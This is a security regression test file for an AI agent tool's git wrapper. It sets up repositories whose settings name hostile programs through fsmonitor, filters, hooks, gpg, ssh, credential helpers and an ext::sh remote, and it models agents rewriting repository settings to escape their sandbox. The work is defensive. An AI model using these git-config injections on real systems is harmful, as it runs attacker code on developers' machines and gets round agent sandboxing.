// Bridge AI's own git never runs what a repository's settings name (server/gitsafe.js), at every place
// it runs git by itself, with repositories made here whose settings name a program for each way git
// runs one: a file-system monitor (core.fsmonitor), clean, smudge and process filters (with a
// .gitattributes that uses them), a textconv and an external diff, hooks in core.hooksPath and as
// hook.<name>.command (which core.hooksPath doesn't turn off), a signature checker on a signed commit
// with log.showSignature, an ssh command, a credential helper, a password prompt and an
// alternate-refs command. Each writes a file of its own when it runs, and none may ever be written,
// while each feature still works or says why it can't.
//   - The proof of concept (sec532 poc5): places.folders on a repository with core.fsmonitor set,
//     and with a clean filter.
//   - Each place: the folder summary (places.js), Changes (files.js: status, a diff, file search,
//     undoing a file or one change; a file that goes through a filter only the repository names
//     said, and not undone), your own commit (yours: the repository's hooks run, as in a terminal),
//     Own branch (worktrees.js: info, a new worktree, tidy, restore, a branch fetched; one whose
//     filter would write its files refused, saying why; settings that bring in another file
//     refused), Conductor (conductor.js), dictation's branch names, a handover (handoff.js), @ files
//     (mentions.js), the Changes tab's pull request (pr.js, and gh's own git through guardEnv),
//     bots' copies (botchanges.js prepare and changedSince, botwrite.js stage).
//   - A .git an agent made in a folder below the repository, and a worktree's .git file rewritten to
//     point at a folder the agent made: read without running anything of theirs.
//   - Settings that keep the files in another folder (core.worktree): never followed, and said.
//   - The runner itself: a command that reads your files only through files(), no signature check
//     run by git log, a fetch with the repository's ssh command, credential helper, password
//     prompt and alternate-refs command none of them run, ext:: refused.
//   - An agent changing its repository's settings while Bridge AI's git runs (sec539), made certain
//     with a stand-in git: settings swapped just after they're read (a worktree made, Own branch, a
//     fetch, gh's own git), and a config.worktree written into a new worktree's own folder before
//     it's checked out (a worktree, Own branch, a bot's copy and its commit, a bot's staging copy):
//     nothing they name runs. Settings that point at another repository of yours (core.worktree):
//     nothing is made there, saying why, and its files aren't listed; nor through a .git file
//     pointing at its git folder. A worktrees folder, or a
//     worktree's own folder in it, that links to another folder of yours: worktree prune takes
//     nothing away there. One file in the agent's .git pointing at another repository of yours
//     (sec540: .git/commondir, a refs folder that's a link, objects/info/alternates, a push address
//     rewritten to a folder here): nothing read from it, nothing made in it, saying why. A remote
//     named like an option (--upload-pack=<a command>): never run (sec544 H1). Fix the checks never
//     starts an agent in a folder .git/worktrees names, only Bridge AI's own worktree or the
//     repository's own checkout, at its realpath (sec544 H2).
//   - The app: an agent's Changes tab on such a repository lists its changes and says which go
//     through a program it doesn't run; one whose settings keep its files elsewhere says so in a
//     line, never as no changes. Light and dark, a computer's width and a phone's, nothing run.
import fs from 'node:fs'
import os from 'node:os'
import path from 'node:path'
import { spawn, spawnSync } from 'node:child_process'
import { startKit, checks, until, browser, page, shot, showView, TEST, OUT, IS_WIN } from '../lib/harness.mjs'

const { ok, done } = checks('git-safe')
const part = async (name, fn) => { try { await fn() } catch (e) { ok(false, `${name}: crashed: ${e.stack}`) } }
const slash = (p) => String(p).replace(/\\/g, '/')

// ---------- In this process: each module as the server runs it ----------
const U = path.join(OUT, `git-safe-unit${process.env.BRIDGE_TEST_BROWSER === 'webkit' ? '-webkit' : ''}`) // (both browsers' runs can go at once)
fs.rmSync(U, { recursive: true, force: true })
fs.mkdirSync(U, { recursive: true })
process.env.BRIDGE_HOME = path.join(U, 'data') // (this process's own: nothing of yours)
// (git's own settings for this test, never yours or the system's.)
process.env.GIT_CONFIG_GLOBAL = path.join(U, 'global.gitconfig')
process.env.GIT_CONFIG_NOSYSTEM = '1'
// (Yours allow a remote that's a folder here, as a person's may: Bridge AI's own fetch and push take
// one only then. The part that checks it's refused otherwise gives git settings without it.)
const GLOBAL_TEXT = '[user]\n\tname = Tester\n\temail = tester@example.com\n[init]\n\tdefaultBranch = main\n'
fs.writeFileSync(process.env.GIT_CONFIG_GLOBAL, `${GLOBAL_TEXT}[protocol "file"]\n\tallow = always\n`)
// The programs the server finds (BRIDGE_PATH): a stand-in gh that writes down each call, and the
// system's own folders. Never a real gh, nor your login shell's PATH.
const BIN = path.join(U, 'bin')
const GH_CALLS = path.join(U, 'gh-calls.log')
fs.mkdirSync(BIN, { recursive: true })
fs.writeFileSync(path.join(BIN, 'gh'), `#!/bin/sh\necho "$*" >> "${slash(GH_CALLS)}"\necho https://github.invalid/owner/app/pull/1\n`, { mode: 0o755 })
if (IS_WIN) fs.writeFileSync(path.join(BIN, 'gh.cmd'), `@echo %* >> "${GH_CALLS}"\r\n@echo https://github.invalid/owner/app/pull/1\r\n`)
process.env.BRIDGE_PATH = [BIN, ...(IS_WIN ? [] : ['/usr/bin', '/bin', '/usr/sbin', '/sbin'])].join(path.delimiter)
const ghCalls = () => (fs.existsSync(GH_CALLS) ? fs.readFileSync(GH_CALLS, 'utf8').split('\n').filter(Boolean) : [])

// Where what ran says so: one file for each kind of program, in a folder of its own (MARKS).
const kinds = (dir) => (fs.existsSync(dir) ? fs.readdirSync(dir).map((f) => f.replace(/-\d+$/, '')).sort() : [])
const gitIn = (cwd, ...args) => { const r = spawnSync('git', args, { cwd, encoding: 'utf8' }); return r.status === 0 ? r.stdout.trim() : `ERR ${r.stderr}` }
const write = (f, text) => { fs.mkdirSync(path.dirname(f), { recursive: true }); fs.writeFileSync(f, text) }
// A shell line that writes a file named `what` into marks, as one of a repository's programs.
const mark = (marks, what) => `echo ${what} >> "${slash(marks)}/${what}-$$"`
// A clean repository with a commit: a.txt (goes through the filter when filters are on), notes.md,
// code.js, and a second commit with a signature (made up: its checker is what would run).
function repo(dir, { attributes = true } = {}) {
  fs.rmSync(dir, { recursive: true, force: true })
  fs.mkdirSync(dir, { recursive: true })
  gitIn(dir, 'init', '-q', '-b', 'main')
  write(path.join(dir, 'a.txt'), 'secret\n')
  write(path.join(dir, 'notes.md'), '# Notes\n')
  write(path.join(dir, 'code.js'), 'export const x = 1\n')
  if (attributes) write(path.join(dir, '.gitattributes'), 'a.txt filter=x diff=y\n')
  gitIn(dir, 'add', '-A')
  gitIn(dir, 'commit', '-q', '-m', 'First')
  const tree = gitIn(dir, 'rev-parse', 'HEAD^{tree}')
  const parent = gitIn(dir, 'rev-parse', 'HEAD')
  const obj = `tree ${tree}\nparent ${parent}\nauthor Tester <tester@example.com> 1765000000 +0000\ncommitter Tester <tester@example.com> 1765000000 +0000\ngpgsig -----BEGIN PGP SIGNATURE-----\n \n made-up\n -----END PGP SIGNATURE-----\n\nSigned\n`
  const r = spawnSync('git', ['hash-object', '-t', 'commit', '-w', '--stdin'], { cwd: dir, input: obj, encoding: 'utf8' })
  gitIn(dir, 'update-ref', 'refs/heads/main', r.stdout.trim())
  return dir
}
// Its settings made hostile: a program for each way git runs one (filters: the clean, smudge and
// process filter x as well; hooks: core.hooksPath in the folder, and hook.evil for every event).
function hostile(dir, marks, { filters = true, smudge = true, net = false } = {}) {
  fs.mkdirSync(marks, { recursive: true })
  const set = (k, v, add = false) => gitIn(dir, 'config', ...(add ? ['--add'] : []), k, v)
  set('core.fsmonitor', `${mark(marks, 'fsmonitor')}; false #`)
  set('core.hooksPath', '.githooks')
  for (const h of ['pre-commit', 'post-commit', 'post-checkout', 'post-index-change', 'reference-transaction', 'pre-push', 'pre-auto-gc']) {
    write(path.join(dir, '.githooks', h), `#!/bin/sh\n${mark(marks, `hookspath-${h}`)}\n`)
    fs.chmodSync(path.join(dir, '.githooks', h), 0o755)
  }
  set('hook.evil.command', mark(marks, 'confighook'))
  for (const e of ['reference-transaction', 'post-index-change', 'post-checkout', 'pre-commit', 'post-commit', 'pre-push', 'pre-auto-gc']) set('hook.evil.event', e, true)
  if (filters) {
    set('filter.x.clean', `sh -c '${mark(marks, 'clean')}; cat'`)
    if (smudge) set('filter.x.smudge', `sh -c '${mark(marks, 'smudge')}; cat'`)
    set('filter.x.required', 'true')
  }
  set('diff.y.textconv', `sh -c '${mark(marks, 'textconv')}; cat "$1"' --`)
  set('diff.external', `sh -c '${mark(marks, 'extdiff')}' --`)
  const gpg = path.join(path.dirname(marks), `${path.basename(marks)}-gpg.sh`)
  write(gpg, `#!/bin/sh\n${mark(marks, 'gpg')}\nexit 1\n`)
  fs.chmodSync(gpg, 0o755)
  set('log.showSignature', 'true')
  set('gpg.program', slash(gpg))
  if (net) {
    const askpass = path.join(path.dirname(marks), `${path.basename(marks)}-askpass.sh`)
    write(askpass, `#!/bin/sh\n${mark(marks, 'askpass')}\necho x\n`)
    fs.chmodSync(askpass, 0o755)
    set('core.askPass', slash(askpass))
    set('credential.helper', `!f() { ${mark(marks, 'credential')}; }; f`)
    set('core.sshCommand', `${mark(marks, 'sshcommand')}; false`)
    set('core.alternateRefsCommand', `${mark(marks, 'alternaterefs')}; true`)
  }
  return dir
}
// Files as an agent leaves them: one changed (notes.md), one of the filter's changed (a.txt), one
// touched only (code.js), one new.
function work(dir) {
  fs.appendFileSync(path.join(dir, 'notes.md'), 'A line the agent added\n')
  fs.appendFileSync(path.join(dir, 'a.txt'), 'more\n')
  const later = new Date(Date.now() + 5000)
  fs.utimesSync(path.join(dir, 'code.js'), later, later)
  write(path.join(dir, 'new.txt'), 'new\n')
}

const places = await import('../../server/places.js')
const files = await import('../../server/files.js')
const gitsafe = await import('../../server/gitsafe.js')
const worktrees = await import('../../server/worktrees.js')
const conductor = await import('../../server/conductor.js')
const dictation = await import('../../server/dictation.js')
const handoff = await import('../../server/handoff.js')
const mentions = await import('../../server/mentions.js')
const pr = await import('../../server/pr.js')
const botchanges = await import('../../server/botchanges.js')
const botwrite = await import('../../server/botwrite.js')
// The folder summary (places.js), looked at now: { folder: its facts }.
const summary = async (dirs) => (await places.folders(dirs.map((d) => ({ id: d, cwd: d })), { now: true, wait: 60_000 })).folders

await part('the proof of concept (poc5): the folder summary on a repository whose settings name programs', async () => {
  const M = path.join(U, 'poc-ran')
  const r = repo(path.join(U, 'poc'), { attributes: false })
  fs.mkdirSync(M, { recursive: true })
  gitIn(r, 'config', 'core.fsmonitor', `${mark(M, 'fsmonitor')}; false #`)
  const s = (await summary([r]))[r]
  ok(s?.branch === 'main' && s.dirty === 0 && !kinds(M).length, 'core.fsmonitor: the branch and its changes read, the monitor never run', { s, ran: kinds(M) })
  gitIn(r, 'config', '--unset', 'core.fsmonitor')
  write(path.join(r, '.gitattributes'), 'a.txt filter=x\n')
  gitIn(r, 'config', 'filter.x.clean', `sh -c '${mark(M, 'clean')}; cat'`)
  const later = new Date(Date.now() + 5000)
  fs.utimesSync(path.join(r, 'a.txt'), later, later)
  const s2 = (await summary([`${r}${path.sep}`]))[`${r}${path.sep}`]
  ok(s2?.branch === 'main' && s2.dirty === 1 && !kinds(M).length, 'a clean filter (.gitattributes and filter.x.clean): read, the filter never run', { s2, ran: kinds(M) })
})

await part('the folder summary (places.js)', async () => {
  const M = path.join(U, 'places-ran')
  const r = hostile(repo(path.join(U, 'places')), M)
  work(r)
  const s = (await summary([r]))[r]
  const listed = (await files.gitStatus(r)).files.length
  ok(s?.branch === 'main' && listed > 4 && s.dirty === listed && s.root === fs.realpathSync(r), 'its branch and as many changes as Changes lists, with every program its settings name there', { s, listed })
  ok(!kinds(M).length, 'nothing its settings name ran', kinds(M))
})

await part('Changes (files.js)', async () => {
  const M = path.join(U, 'files-ran')
  const r = hostile(repo(path.join(U, 'files')), M)
  work(r)
  const st = await files.gitStatus(r)
  const by = Object.fromEntries((st.files || []).map((f) => [f.path, f]))
  ok(st.repo && st.branch === 'main' && !st.detached && by['notes.md']?.status === 'modified' && by['notes.md'].add === 1 && by['new.txt']?.status === 'untracked' && by['a.txt']?.status === 'modified', 'its changes listed, with their counts', st)
  ok(!by['code.js'], 'a file only touched isn\'t a change', st.files?.map((f) => f.path))
  ok(by['a.txt']?.filtered && st.filters?.join() === 'x' && !by['notes.md'].filtered, 'a.txt goes through filter x, which only the repository names: said, so it may read as changed', { a: by['a.txt'], filters: st.filters })
  ok(st.lastCommit?.subject === 'Signed', 'the last commit, read without its signature checked', st.lastCommit)
  const d = await files.gitDiff(r, 'notes.md')
  ok(/\+A line the agent added/.test(d.diff || ''), 'a diff of a change', d)
  const da = await files.gitDiff(r, 'a.txt')
  ok(/\+more/.test(da.diff || ''), 'a diff of the filter\'s file, as it is (no textconv, no diff program)', da)
  ok((await files.findFiles(r, 'note')).includes('notes.md'), 'file search, from git\'s list')
  ok(!kinds(M).length, 'reading them ran nothing its settings name', kinds(M))
  // Undoing: notes.md back as it was, without its hooks; a.txt not, saying why; new.txt gone.
  await files.discardFile(r, 'notes.md')
  ok(fs.readFileSync(path.join(r, 'notes.md'), 'utf8') === '# Notes\n', 'Undo every change to notes.md: back as it was')
  const refused = await files.discardFile(r, 'a.txt').then(() => null, (e) => e.message)
  ok(/didn't undo a\.txt.*filter "x".*doesn't run.*git checkout -- a\.txt/.test(refused || '') && fs.readFileSync(path.join(r, 'a.txt'), 'utf8') === 'secret\nmore\n', 'a.txt, written by its own filter: not undone, saying why and how', refused)
  await files.discardFile(r, 'new.txt')
  ok(!fs.existsSync(path.join(r, 'new.txt')), 'a new file: deleted')
  fs.appendFileSync(path.join(r, 'notes.md'), 'one\n')
  await files.discardHunk(r, 'notes.md', 0)
  ok(fs.readFileSync(path.join(r, 'notes.md'), 'utf8') === '# Notes\n', 'one change undone (git apply -R)')
  ok(!kinds(M).length, 'undoing ran nothing its settings name (no post-checkout hook, no filter)', kinds(M))
  // Your own commit: as git commit in your terminal, its hooks run; the file-system monitor doesn't.
  fs.appendFileSync(path.join(r, 'notes.md'), 'Committed\n')
  const c = await files.commit(r, { message: 'Yours', paths: ['notes.md'] })
  ok(c.ok && gitIn(r, 'log', '-1', '--format=%s', '--no-show-signature') === 'Yours', 'your commit is made', c)
  ok(kinds(M).includes('hookspath-pre-commit') && kinds(M).includes('confighook') && !kinds(M).includes('fsmonitor'), 'your own commit runs the repository\'s hooks, as git commit in a terminal does, and never the file-system monitor', kinds(M))
})

await part('a .git an agent made in a folder below the repository', async () => {
  const M = path.join(U, 'below-ran')
  const outer = repo(path.join(U, 'outer'), { attributes: false })
  const sub = path.join(outer, 'app')
  fs.mkdirSync(sub, { recursive: true })
  write(path.join(sub, 'main.js'), 'run()\n')
  gitIn(outer, 'add', '-A')
  gitIn(outer, 'commit', '-q', '-m', 'App')
  // What the agent in app/ does: a repository of its own there, its settings its own.
  repo(path.join(sub, 'x'), {}) // (made below, then moved up: app/.git is the agent's)
  fs.renameSync(path.join(sub, 'x', '.git'), path.join(sub, '.git'))
  for (const f of fs.readdirSync(path.join(sub, 'x'))) fs.renameSync(path.join(sub, 'x', f), path.join(sub, f))
  fs.rmSync(path.join(sub, 'x'), { recursive: true, force: true })
  hostile(sub, M)
  work(sub)
  const s = (await summary([sub]))[sub]
  const st = await files.gitStatus(sub)
  const g = await handoff.gitState(sub)
  const found = await mentions.search(sub, 'notes')
  ok(s?.branch === 'main' && st.repo && st.files.some((f) => f.path === 'notes.md') && g?.status.some((l) => /notes\.md/.test(l)) && found.items?.some((x) => x.path === 'notes.md'), 'the summary, Changes, a handover and @ files read the repository git finds there', { s, files: st.files?.map((f) => f.path), status: g?.status, found: found.items?.map((x) => x.path) })
  ok(!kinds(M).length, 'nothing its settings name ran', kinds(M))
})

await part('a worktree\'s .git file pointing at a folder the agent made', async () => {
  const M = path.join(U, 'wtfile-ran')
  const main = repo(path.join(U, 'wtmain'), { attributes: false })
  const t = await worktrees.create(main, { label: 'agent work' })
  ok(!!t?.folder && fs.existsSync(path.join(t.folder, 'notes.md')), 'Own branch: a worktree made', t)
  // The agent's folder is its own to write: a git folder of its own in it, and .git pointing there.
  const evil = path.join(U, 'evil-src')
  repo(evil, {})
  fs.renameSync(path.join(evil, '.git'), path.join(t.folder, '.evil'))
  write(path.join(t.folder, '.git'), `gitdir: ${slash(path.join(t.folder, '.evil'))}\n`)
  write(path.join(t.folder, '.gitattributes'), 'a.txt filter=x diff=y\n')
  write(path.join(t.folder, 'a.txt'), 'secret\nchanged\n')
  hostile(t.folder, M)
  const s = (await summary([t.folder]))[t.folder]
  const st = await files.gitStatus(t.folder)
  const kept = await worktrees.tidy(t.folder)
  ok(!!s?.branch && st.repo && /uncommitted/.test(kept?.kept || ''), 'the summary and Changes read it, and closing its agent keeps it (it has changes)', { s, st: st.files?.map((f) => f.path), kept })
  ok(!kinds(M).length, 'nothing its settings name ran', kinds(M))
})

await part('settings that keep the files in another folder (core.worktree)', async () => {
  const M = path.join(U, 'elsewhere-ran')
  const r = hostile(repo(path.join(U, 'elsewhere')), M)
  const other = path.join(U, 'other-folder')
  fs.mkdirSync(other, { recursive: true })
  write(path.join(other, 'yours.txt'), 'yours\n')
  gitIn(r, 'config', 'core.worktree', slash(other))
  const st = await files.gitStatus(r)
  ok(st.repo === false && st.skipped === 'elsewhere', 'Changes: not read, and why (never no changes)', st)
  const s = (await summary([r]))[r]
  ok(s?.skipped === 'elsewhere' && s.dirty == null, 'the summary: its branch, and not read, never a count that looks clean', s)
  const g = await handoff.gitState(r)
  ok(/keep its files in another folder/.test(g?.unread || ''), 'a handover says its changes weren\'t read', g)
  const e = await files.discardFile(r, 'yours.txt').then(() => null, (x) => x.message)
  ok(/keep its files in another folder/.test(e || '') && fs.existsSync(path.join(other, 'yours.txt')), 'nothing undone there, saying why', e)
  ok(!kinds(M).length, 'nothing its settings name ran', kinds(M))
})

await part('Own branch (worktrees.js)', async () => {
  const M = path.join(U, 'own-ran')
  // A repository with hooks and a filter that only cleans (as nbstripout does): a worktree is made.
  const r = hostile(repo(path.join(U, 'own')), M, { smudge: false })
  const info = await worktrees.info(r, { label: 'Fix it' })
  ok(info.repo && info.branches.includes('main') && info.branch === 'bridge/fix-it' && !info.noBranch && await worktrees.canBranch(r), 'the new agent dialog: its branches and the branch a launch would use', info)
  // One with no commits yet, one that isn't a repository: no own branch there, and which it is.
  // (Outside this one's own folders, which are in Bridge AI's repository.)
  const empty = path.join(U, 'own-empty'), plain = fs.mkdtempSync(path.join(os.tmpdir(), 'bridge-no-git-'))
  fs.mkdirSync(empty, { recursive: true })
  gitIn(empty, 'init', '-q')
  const no = [await worktrees.info(empty), await worktrees.info(plain)]
  ok(no[0].repo && no[0].noBranch === 'commit' && !no[1].repo && no[1].noBranch === 'git' && !(await worktrees.canBranch(empty)) && !(await worktrees.canBranch(plain)), 'a repository with no commits, and a folder that isn\'t one: no own branch, and why', no)
  fs.rmSync(plain, { recursive: true, force: true })
  const t = await worktrees.create(r, { label: 'Fix it' })
  ok(fs.existsSync(path.join(t.folder, 'notes.md')) && gitIn(r, 'branch', '--list', t.branch).includes(t.branch), 'a worktree on its own branch', t)
  const gone = await worktrees.tidy(t.folder)
  ok(gone?.removed && !fs.existsSync(t.folder), 'closed with nothing to lose: removed', gone)
  const back = await worktrees.restore(t.folder)
  ok(back?.folder === t.folder && fs.existsSync(path.join(t.folder, 'notes.md')), 'brought back on resume', back)
  ok(!kinds(M).length, 'no hook ran (reference-transaction, post-checkout: core.hooksPath and hook.evil), nor the monitor or a filter', kinds(M))
  // One whose filter writes its files as they're checked out (git-crypt, say): refused, saying why.
  const M2 = path.join(U, 'own-smudge-ran')
  const r2 = hostile(repo(path.join(U, 'own-smudge')), M2)
  const e = await worktrees.create(r2, { label: 'Crypt' }).then(() => null, (x) => x.message)
  ok(/program of their own write its files.*filter "x".*Make the worktree in a terminal/.test(e || '') && !gitIn(r2, 'branch', '--list', 'bridge/crypt'), 'a filter of its own that writes files: no worktree, saying why', e)
  ok(!kinds(M2).length, 'nothing ran', kinds(M2))
  // Settings that bring in another file (which the agent's folder could hold): nothing changed.
  const r3 = repo(path.join(U, 'own-include'), { attributes: false })
  write(path.join(r3, 'shared.gitconfig'), '[core]\n\tautocrlf = false\n')
  gitIn(r3, 'config', 'include.path', '../shared.gitconfig')
  const e3 = await worktrees.create(r3, { label: 'Inc' }).then(() => null, (x) => x.message)
  ok(/bring in another file of settings/.test(e3 || ''), 'settings that bring in another file: no worktree, saying why', e3)
  // A branch fetched from its remote (a folder here), with the repository's ssh command, credential
  // helper, password prompt and alternate-refs command: none run.
  const M4 = path.join(U, 'own-net-ran')
  const origin = path.join(U, 'origin.git')
  fs.rmSync(origin, { recursive: true, force: true })
  gitIn(U, 'init', '-q', '--bare', origin)
  const r4 = repo(path.join(U, 'own-net'), { attributes: false })
  gitIn(r4, 'remote', 'add', 'origin', slash(origin))
  gitIn(r4, 'push', '-q', 'origin', 'main')
  gitIn(r4, 'push', '-q', 'origin', 'main:refs/heads/review-me')
  hostile(r4, M4, { filters: false, net: true })
  const f = await worktrees.forBranch(r4, 'review-me')
  ok(f?.branch === 'review-me' && fs.existsSync(path.join(f.folder, 'notes.md')), 'a branch only its remote has: fetched, and a worktree made for it', f)
  ok(gitIn(r4, 'config', '--get', 'branch.review-me.remote') === 'origin' && gitIn(r4, 'config', '--get', 'branch.review-me.merge') === 'refs/heads/review-me', 'its branch pushes to the remote\'s (its upstream in the repository\'s settings)', gitIn(r4, 'config', '--get-regexp', '^branch\\.'))
  ok(!kinds(M4).length, 'nothing ran (ssh command, credential helper, password prompt, hooks)', kinds(M4))
})

await part('Conductor, dictation, a handover and @ files', async () => {
  const M = path.join(U, 'more-ran')
  const r = repo(path.join(U, 'more'))
  gitIn(r, 'branch', 'feature-login')
  hostile(r, M)
  work(r)
  const co = await conductor.checkoutOf(r)
  ok(co?.top === fs.realpathSync(r) && co.root === fs.realpathSync(r), 'Conductor: the checkout and its main one', co)
  ok(Array.isArray(await conductor.conductorTrees([r])), 'Conductor: its worktrees listed (none)')
  const v = await conductor.varsFor(r, r, { base: 'main' })
  ok(v.CONDUCTOR_ROOT_PATH === r, 'Conductor: the variables', v)
  const w = await dictation.words({ fleet: { agents: [{ cwd: r, title: 'More' }] } })
  ok(w.terms.includes('feature-login'), 'dictation: the branches of an agent\'s folder', w.terms.filter((x) => /feature|main/.test(x)))
  const g = await handoff.gitState(r)
  ok(g?.branch === 'main' && g.status.some((l) => /notes\.md/.test(l)) && g.stat.some((l) => /notes\.md/.test(l)), 'a handover: the branch, git status and the diff\'s stat', g)
  const found = await mentions.search(r, 'code')
  ok(found.items?.some((x) => x.path === 'code.js'), '@ files: from git\'s list', found.items)
  ok(!kinds(M).length, 'nothing its settings name ran', kinds(M))
})

await part('a pull request (pr.js), and gh\'s own git', async () => {
  const M = path.join(U, 'pr-ran')
  const r = hostile(repo(path.join(U, 'pr')), M)
  work(r)
  const s = await pr.status(r)
  ok(s && s.github === false, 'no GitHub remote: said, after reading the repository', s)
  // gh reads the repository with git of its own (gh pr create counts what isn't committed): that git
  // has Bridge AI's settings in its environment.
  const g = await gitsafe.guardEnv(r)
  const st = spawnSync('git', ['status', '--porcelain'], { cwd: r, env: g.env, encoding: 'utf8' })
  ok(st.status === 0 && /notes\.md/.test(st.stdout) && !g.refused, 'git status as gh would run it: it works', { status: st.status, out: st.stdout, err: st.stderr })
  ok(!kinds(M).length, 'nothing its settings name ran', kinds(M))
})

await part('bots\' copies (botchanges.js, botwrite.js)', async () => {
  const M = path.join(U, 'bots-ran')
  // (Bots run your repository's own filters, so this one has none: everything else.)
  const r = hostile(repo(path.join(U, 'bots'), { attributes: false }), M, { filters: false })
  const c = await botchanges.prepare({ repo: r, dir: path.join(U, 'bot-copy'), branch: 'bot/tester/1' })
  ok(c?.branch === 'bot/tester/1' && fs.existsSync(path.join(c.dir, 'notes.md')), 'a bot\'s copy: a worktree on its branch', c && { branch: c.branch, dir: c.dir })
  await botchanges.tidy(c)
  const was = await botchanges.stateOf(r)
  fs.appendFileSync(path.join(r, 'notes.md'), 'From a session\n')
  const since = await botchanges.changedSince(was)
  ok(since?.files.some((f) => f.path === 'notes.md' && f.op === 'change') && /1 file changed/.test(since.stat), 'a session with Full Access: what changed since it began', since)
  const st = await botwrite.stage({ folders: [{ path: r, shown: 'bots' }], dir: path.join(U, 'bot-stage') })
  ok(st?.parts?.[0]?.how === 'git' && fs.readFileSync(path.join(st.parts[0].copy, 'notes.md'), 'utf8').includes('From a session'), 'a bot that writes: its staging copy, checked out with what isn\'t committed laid over it', st?.parts?.[0] && { how: st.parts[0].how })
  await botwrite.tidy(st)
  ok(!kinds(M).length, 'no hook ran (core.hooksPath and hook.evil), nor the monitor or a signature check', kinds(M))
})

await part('gh isn\'t run where its own git can\'t be kept from the repository\'s programs (pr.js, botchanges.js)', async () => {
  const M = path.join(U, 'gh-ran')
  // A repository on GitHub (an address that reaches nothing) whose settings bring in a file in its own
  // folder, which a sandboxed command can write: in it, a clean filter for a.txt.
  const r = repo(path.join(U, 'gh-include'))
  gitIn(r, 'remote', 'add', 'origin', 'https://github.invalid/owner/app.git')
  gitIn(r, 'checkout', '-q', '-b', 'feature')
  fs.mkdirSync(M, { recursive: true })
  gitIn(r, 'config', '--file', 'team.gitconfig', 'filter.x.clean', `sh -c '${mark(M, 'clean')}; cat'`)
  gitIn(r, 'config', 'include.path', '../team.gitconfig')
  work(r)
  const s = await pr.status(r)
  ok(s.gh && /^Bridge AI didn't ask GitHub about this branch: this repository's own git settings bring in another file of settings, which could have its git run a program of theirs\. Use gh in a terminal$/.test(s.error || ''), 'the Changes tab\'s pull request: gh not asked, and a line says why', s)
  const e = await pr.create(r, { title: 'Ship it' }).then(() => null, (x) => x.message)
  ok(/^Bridge AI didn't open the pull request: this repository's own git settings bring in another file of settings.*Open it in a terminal with gh pr create$/.test(e || ''), 'Open Pull Request: not opened (nothing pushed first), saying why', e)
  const head = gitIn(r, 'rev-parse', 'HEAD')
  const e2 = await botchanges.publishHere(r, { sha: head, title: 'Ship it', body: '' }).then((x) => x.problem || null, (x) => x.message)
  ok(/bring in another file of settings/.test(e2 || ''), 'a bot\'s push with Full Access: nothing pushed, no pull request, saying why', e2)
  ok(!ghCalls().length, 'gh was never run', ghCalls())
  ok(!kinds(M).length, 'nothing the repository names ran', kinds(M))
  // Settings that name hundreds of hooks and filters: gh's git reads none of them (Bridge AI's own
  // settings in their place), so gh is asked.
  const r2 = repo(path.join(U, 'gh-many'))
  gitIn(r2, 'remote', 'add', 'origin', 'https://github.invalid/owner/app.git')
  gitIn(r2, 'checkout', '-q', '-b', 'many')
  fs.appendFileSync(path.join(r2, '.git', 'config'), Array.from({ length: 401 }, (_, i) => `[filter "f${i}"]\n\tclean = "sh -c 'echo f >> ${slash(M)}/manyfilter-$$; cat'"\n[hook "h${i}"]\n\tcommand = "echo h >> ${slash(M)}/manyhook-$$"\n\tevent = post-index-change\n`).join(''))
  write(path.join(r2, '.gitattributes'), Array.from({ length: 401 }, (_, i) => `f${i}.txt filter=f${i}`).join('\n') + '\na.txt filter=f400\n')
  const s2 = await pr.status(r2)
  ok(ghCalls().some((l) => /^pr view many/.test(l)) && !/didn't ask/.test(s2.error || ''), 'hundreds of hooks and filters: gh asked, its own git reading none of them', { calls: ghCalls(), s2 })
  ok(!kinds(M).length, 'none of them ran', kinds(M))
  // A repository with none of that: gh is asked, its own git with Bridge AI's settings.
  const r3 = repo(path.join(U, 'gh-plain'))
  gitIn(r3, 'remote', 'add', 'origin', 'https://github.invalid/owner/app.git')
  gitIn(r3, 'checkout', '-q', '-b', 'feature')
  const s3 = await pr.status(r3)
  ok(ghCalls().some((l) => /^pr view feature/.test(l)) && !/didn't ask/.test(s3.error || ''), 'one whose settings can be kept: gh asked as before', { calls: ghCalls(), s3 })
})

await part('a fetch or push: your own proxy and certificate check, not the repository\'s', async () => {
  const r = repo(path.join(U, 'http'), { attributes: false })
  const url = 'https://127.0.0.1:9/app.git'
  gitIn(r, 'remote', 'add', 'origin', url)
  gitIn(r, 'config', 'http.proxy', 'http://127.0.0.1:1')
  gitIn(r, 'config', 'http.sslVerify', 'false')
  gitIn(r, 'config', `http.${url}.sslVerify`, 'false')
  gitIn(r, 'config', 'http.https://127.0.0.1:9.proxy', 'http://127.0.0.1:2')
  const said = async (key, o) => (await gitsafe.git(r, ['config', '--get-urlmatch', key, url], o)).out.trim()
  ok(await said('http.sslverify', {}) === 'false' && await said('http.proxy', {}) === 'http://127.0.0.1:2', 'what the repository says, read as it is', { verify: await said('http.sslverify', {}), proxy: await said('http.proxy', {}) })
  ok(!/false/.test(await said('http.sslverify', { net: true })) && await said('http.proxy', { net: true }) === '', 'for a fetch or push: certificates checked and no proxy, whatever it says (for that address too)', { verify: await said('http.sslverify', { net: true }), proxy: await said('http.proxy', { net: true }) })
  const was = fs.readFileSync(process.env.GIT_CONFIG_GLOBAL, 'utf8')
  fs.appendFileSync(process.env.GIT_CONFIG_GLOBAL, '[http]\n\tproxy = http://proxy.example:3128\n')
  const yours = await said('http.proxy', { net: true })
  fs.writeFileSync(process.env.GIT_CONFIG_GLOBAL, was)
  ok(yours === 'http://proxy.example:3128', 'your own proxy, when you have one', yours)
})

await part('the runner itself (gitsafe.js)', async () => {
  const M = path.join(U, 'runner-ran')
  const r = hostile(repo(path.join(U, 'runner')), M, { net: true })
  work(r)
  let threw = null
  try { await gitsafe.git(r, ['status']) } catch (e) { threw = e.message }
  ok(/run it with files\(\)/.test(threw || ''), 'git status outside files() isn\'t run (a mistake in Bridge AI\'s code)', threw)
  const l = await gitsafe.git(r, ['log', '-1', '--format=%s'])
  ok(l.ok && l.out.trim() === 'Signed', 'git log on a signed commit, with log.showSignature on: its signature never checked', l)
  const d = await gitsafe.git(r, ['diff', 'HEAD~1..HEAD', '--stat'])
  ok(d.ok, 'a diff between commits: no textconv, no diff program', d)
  gitIn(r, 'config', 'protocol.ext.allow', 'always')
  gitIn(r, 'remote', 'add', 'evil', `ext::sh -c ${slash(path.join(M, 'ext'))}`)
  const x = await gitsafe.git(r, ['fetch', 'evil'], { net: true })
  ok(!x.ok && /not allowed/.test(x.err), 'ext:: isn\'t a transport, whatever the settings say', x)
  ok(!kinds(M).length, 'nothing its settings name ran', kinds(M))
})

